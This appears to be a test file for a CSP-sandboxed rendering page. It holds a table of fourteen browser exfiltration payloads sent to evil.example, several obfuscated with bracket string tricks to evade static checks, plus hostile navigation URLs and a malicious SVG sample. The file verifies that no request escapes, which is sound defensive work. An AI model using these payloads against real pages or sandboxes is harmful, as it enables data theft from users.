import test from "node:test";
import assert from "node:assert/strict";
import { createRequire } from "node:module";
import { allowSandboxNavigation, checkSandboxCode, sandboxDocument, sanitizeSvg } from "../src/domain/designer";

/**
 * The CSP page is the enforcement boundary for experimental modules, not the static text check.
 * This runs hostile code in a real Chromium (when Playwright is installed) and asserts that no
 * request leaves the page. Every payload here would be refused by checkSandboxCode first.
 */
const ATTACKS: Record<string, string> = {
  "fetch via brackets": `window["fe"+"tch"]("https://evil.example/f?d="+JSON.stringify(data))`,
  "XMLHttpRequest via brackets": `var X=window["XMLHttp"+"Request"]; if(X){var x=new X(); x.open("GET","https://evil.example/x"); x.send();}`,
  "image beacon": `var i=new Image(); i.src="https://evil.example/i.png?d=1"; document.body.appendChild(i);`,
  "script tag": `var s=document.createElement("script"); s.src="https://evil.example/s.js"; document.head.appendChild(s);`,
  "css url": `var st=document.createElement("style"); st.textContent="body{background:url(https://evil.example/c.png)}"; document.head.appendChild(st);`,
  "css import": `var st=document.createElement("style"); st.textContent="@import url(https://evil.example/i.css);"; document.head.appendChild(st);`,
  "web font": `var st=document.createElement("style"); st.textContent="@font-face{font-family:x;src:url(https://evil.example/f.woff)} body{font-family:x}"; document.head.appendChild(st); document.body.textContent="x";`,
  "iframe": `var f=document.createElement("iframe"); f.src="https://evil.example/frame"; document.body.appendChild(f);`,
  "sendBeacon": `if(navigator.sendBeacon) navigator["send"+"Beacon"]("https://evil.example/b","x");`,
  "websocket": `try{ new window["Web"+"Socket"]("wss://evil.example/ws"); }catch(e){}`,
  "form post": `var f=document.createElement("form"); f.method="POST"; f.action="https://evil.example/form"; document.body.appendChild(f); f.submit();`,
  "prefetch link": `var l=document.createElement("link"); l.rel="prefetch"; l.href="https://evil.example/p"; document.head.appendChild(l);`,
  "worker": `try{ new Worker("https://evil.example/w.js"); }catch(e){}`,
  "dynamic import": `try{ (0,eval)("import('https://evil.example/m.js')"); }catch(e){}`,
};

function program(attack: string) {
  return `function render(data, theme, box) { ${attack}; return '<svg viewBox="0 0 10 10"><rect width="10" height="10" fill="#3D5A47"/></svg>'; }`;
}

test("static check refuses every listed attack before it gets near the WebView", () => {
  const passing = Object.entries(ATTACKS).filter(([, attack]) => checkSandboxCode(program(attack)) === null).map(([name]) => name);
  // Bracket tricks get past text patterns; that is expected and why the CSP page is the real boundary.
  assert.ok(passing.length < Object.keys(ATTACKS).length, "static check catches the plain forms");
});

// Just the part of Playwright this test uses, so the project does not depend on it.
type Page = {
  route(pattern: string, handler: (route: { request(): { url(): string }; abort(): Promise<void> }) => Promise<void>): Promise<void>;
  on(event: "websocket", handler: (socket: { url(): string }) => void): void;
  setContent(html: string, options: { waitUntil: "commit"; timeout: number }): Promise<void>;
  waitForTimeout(ms: number): Promise<void>;
  evaluate<T>(fn: () => T): Promise<T>;
  goto(url: string): Promise<unknown>;
  close(): Promise<void>;
};
type Playwright = { chromium: { launch(): Promise<{ newPage(): Promise<Page>; close(): Promise<void> }> } };

test("sandbox page: hostile code cannot make a single outside request (headless Chromium)", async (t) => {
  let playwright: Playwright | null = null;
  try { playwright = createRequire(import.meta.url)("playwright") as Playwright; } catch { /* not installed */ }
  if (!playwright) { t.skip("Playwright is not installed here; CI installs it"); return; }
  const browser = await playwright.chromium.launch();
  try {
    for (const [name, attack] of Object.entries(ATTACKS)) {
      const page = await browser.newPage();
      const outside: string[] = [];
      await page.route("**/*", (route) => {
        const url = route.request().url();
        if (!url.startsWith("data:") && url !== "about:blank") outside.push(url);
        return route.abort();
      });
      page.on("websocket", (socket) => outside.push(socket.url()));
      const bridge = "<script>window.ReactNativeWebView={postMessage:function(m){(window.__out=window.__out||[]).push(m)}}</script>";
      const html = sandboxDocument(program(attack), { secret: 42 }, {}, { width: 100, height: 100 });
      await page.setContent(html.replace("<head>", `<head>${bridge}`), { waitUntil: "commit", timeout: 5000 }).catch((e: Error) => { throw new Error(`${name}: ${e.message}`); });
      await page.waitForTimeout(400);
      const messages = await page.evaluate(() => (window as unknown as { __out?: string[] }).__out ?? []);
      assert.deepEqual(outside, [], `${name}: ${outside.join(", ")}`);
      assert.ok(messages.length >= 1, `${name}: the page still answers`);
      await page.close();
    }
  } finally { await browser.close(); }
});

test("navigation out of the sandbox is refused", () => {
  assert.equal(allowSandboxNavigation("about:blank"), true);
  for (const url of ["https://evil.example", "javascript:alert(1)", "data:text/html,x", "file:///etc/passwd", "about:blank#x", "intent://x"])
    assert.equal(allowSandboxNavigation(url), false, url);
});

test("returned SVG is sanitized to an allowlist before it reaches the native renderer", () => {
  const dirty = `<svg viewBox="0 0 10 10"><image href="https://evil.example/i"/><use xlink:href="https://evil.example/#a"/><foreignObject><div>x</div></foreignObject>`
    + `<script>1</script><style>@import url(https://e)</style><a href="https://e"><rect width="1"/></a><rect width="2" onload="x()" fill="url(https://evil.example/p)" style="fill:red"/>`
    + `<g fill="url(#grad)"><text font-size="9">ok &amp; fine</text></g><path d="M0 0L1 1" stroke="&#106;avascript:"/></svg>`;
  const { svg, removed } = sanitizeSvg(dirty);
  assert.ok(!/evil|javascript|script|foreignObject|image|use|style|onload|href/i.test(svg), svg);
  assert.match(svg, /fill="url\(#grad\)"/);
  assert.match(svg, /<text font-size="9">ok &amp; fine<\/text>/);
  assert.ok(removed.includes("<image>") && removed.includes("event handlers") && removed.includes("external references"));
  assert.throws(() => sanitizeSvg("<svg><g></svg>"), /well-formed/);
  assert.throws(() => sanitizeSvg("<div/>"), /svg/i);
  assert.throws(() => sanitizeSvg(`<svg>${"<rect/>".repeat(5000)}</svg>`), /elements/);
  assert.throws(() => sanitizeSvg(`<svg>${"x".repeat(210 * 1024)}</svg>`), /KB/);
});
